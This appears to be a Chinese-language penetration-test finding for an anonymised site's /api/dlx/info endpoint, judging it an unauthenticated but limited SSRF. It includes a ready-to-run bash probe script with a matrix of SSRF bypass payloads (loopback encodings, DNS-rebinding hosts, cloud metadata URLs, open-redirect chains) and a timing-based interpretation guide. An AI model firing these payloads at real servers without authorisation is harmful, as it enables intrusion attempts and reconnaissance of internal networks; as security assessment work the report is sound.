# <target> /api/dlx/info —— 零鉴权服务端 URL 取回（受限 SSRF）判定

## 结论
- 匿名（无 Authorization / X-Telegram-Init-Data / X-API-Key / Origin / Referer / Cookie）即可让服务端代发外连并解析远端页面 → SSRF 原语成立。
- 内网 / 云元数据 / 非标端口 20+ 形态全部不可达、零内容回显 → 不构成内网穿透，评 low。
- 配套 GET /api/dlx/file?t=<令牌> 同样零鉴权，但令牌 HMAC 真校验：篡改签名末位或自造 payload（j 换成内网 URL / ../../etc/passwd，复用原签名）一律 410/64B → 无路径穿越、无任意文件读。
- 危害上限：可作「借用目标机房出口 IP 的抓取/规避溯源通道」，可在目标主机制造对外连接与解析开销（含 84MB 级流式转发带宽放大）。因内网/元数据不可达，不构成内网穿透或凭据获取通道。

## 前置
1. 端口可达。本机直连若被 IP 级封禁（403 + 60B）必须换干净出口；本机 mitm 代理可能改写响应，能直连就 `--noproxy '*'`。
2. 请求体必须 JSON 且带 `Content-Type: application/json`，否则先被 schema 门拦成 422/170B（schema 门 ≠ 鉴权门）。
3. 无需账号 / Cookie / 自定义头。

## 复现脚本
```bash
#!/usr/bin/env bash
# dlx 视频解析族 /api/dlx/info —— 零鉴权服务端 URL 取回（受限 SSRF）判定
# 用法：BASE=https://<target> bash dlx_info_ssrf_probe.sh
set -u
BASE="${BASE:-https://<target>}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

probe_full() {   # 打印 body + 状态/大小/耗时
  printf '\n--- url=%s\n' "$1"
  curl -sS --noproxy '*' -m 40 -A "$UA" -X POST "$BASE/api/dlx/info" \
    -H 'Content-Type: application/json' \
    --data-binary "{\"url\":\"$1\"}" \
    -w '\n[%{http_code} %{size_download}B %{time_total}s]\n'
}

probe_brief() {  # 只打印状态/大小/耗时
  printf '%-64s ' "$1"
  curl -sS --noproxy '*' -m 40 -A "$UA" -X POST "$BASE/api/dlx/info" \
    -H 'Content-Type: application/json' \
    --data-binary "{\"url\":\"$1\"}" \
    -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n'
}

echo '== 0) schema 门基线：空 url（期望 200 / 47B 业务文案）=='
probe_full ''

echo '== 1) 主判据：零鉴权取回并解析外部页面（期望 200 / ~831B，含 site/title/dur/videos）=='
probe_full 'https://youtu.be/dQw4w9WgXcQ'

echo '== 2) 内网 / 元数据 / 重绑定 / 跳转器阴性矩阵（期望 47B 或 25B，零内容回显）=='
for u in \
  'http://127.0.0.1:8000/openapi.json' 'http://127.0.0.1:8080/docs' 'http://127.0.0.1/' \
  'http://localhost/' 'http://localhost:8000/' \
  'http://127.1:8000/' 'http://[::1]:8000/' 'http://[::ffff:127.0.0.1]:8000/' \
  'http://2130706433:8000/' 'http://0x7f000001:8000/' \
  'http://127.0.0.1.nip.io:8000/' 'http://localtest.me:8000/' 'http://7f000001.1u.ms:8000/' \
  'http://<site>@127.0.0.1:8000/' \
  'http://10.255.255.1/' 'http://172.16.0.1/' 'http://192.168.0.1/' \
  'http://169.254.169.254/latest/meta-data/' 'http://169.254.169.254.nip.io/latest/meta-data/' \
  'https://httpbin.org/redirect-to?url=http://127.0.0.1:8000/openapi.json' ; do
  probe_brief "$u"
done

echo '== 3) 决定性机制判据：私网恒 ~0.4s 快拒 vs 公网 9~23s 超时 =='
for u in 'http://127.0.0.1:8000/openapi.json' 'http://169.254.169.254/latest/meta-data/' \
         'http://example.com:8080/' 'http://1.1.1.1/' 'http://93.184.216.34/'; do
  probe_brief "$u"
done

echo '== 4) 配套 GET /api/dlx/file?t=<令牌>：零鉴权但 HMAC 真校验 =='
# 取一条真令牌 t（形如 <base64url-payload>.<hex-sig>），然后：
#   a) 篡改签名末位        -> 期望 410 / 64B
#   b) 自造 payload 复用签名 -> 期望 410 / 64B
# 410 说明不存在路径穿越/任意文件读；真令牌请求为实时回源流式转发（无 content-length）
```

## 判据速查
| 现象 | 含义 |
|---|---|
| 200 + ~831B，体内含 site/title/dur/thumb/videos | SSRF 原语成立（服务端真取回并解析） |
| 200 / 47B `{"ok":false,"msg":"Link မမှန်ပါ"}` | 被 URL/端口策略拒（不是鉴权拒） |
| 200 / 25B `{"ok":false,"msg":"fail"}` | 取回失败（跳转器 / 目标不可达） |
| 422 / 170B | 少了 `Content-Type: application/json` |
| 401 / 403 | 该实例加了鉴权门，本条不适用 |
| 410 / 64B（file 端点） | 令牌 HMAC 校验拒绝，排除穿越/任意读 |

## 失败常见原因 / 常见误判
- **只打一次 127.0.0.1:8000 就下结论**：必须做耗时对照。私网目标恒 ~0.43s 快拒；公网 example.com:8080 9.45s、1.1.1.1 12.89s、93.184.216.34 22.92s 才超时 ⇒ 私网/端口判定发生在连接之前，「快拒」不等于「连接被拒」。
- **把 47B 当鉴权拦截**：47B 是业务层 URL 校验文案；匿名主判据能拿 200/831B，说明本端点没有鉴权门。
- **非标端口误判为内网可达**：`http://example.com:8080/` 同样是 47B（9.45s），端口策略先于连接。
- **302 跳转器**：`httpbin.org/redirect-to?url=<内网>` 与 `youtube.com/redirect?q=<内网>` 均回 25B fail，白名单域名 + 跳转也取不到内网。
- **DNS 重绑定**：`127.0.0.1.nip.io` / `localtest.me` / `7f000001.1u.ms` 全 47B。
- **首次 169.254 测出 10s 就当连接证据**：复测 0.43/0.55s 快拒，不稳定样本不计为连接证据。

## 证伪条件
① 任一内网/元数据 URL 回显内部内容 → 升级为内网 SSRF；
② 受支持站点域名 + 302 跳出后能取到内网内容 → 白名单可绕；
③ 匿名请求返回 401/403 → 「零鉴权」不成立；
④ 未覆盖：持有效 Bearer 会话时内网形态是否放开（本轮无有效会话，不影响 ①②③ 的结论）。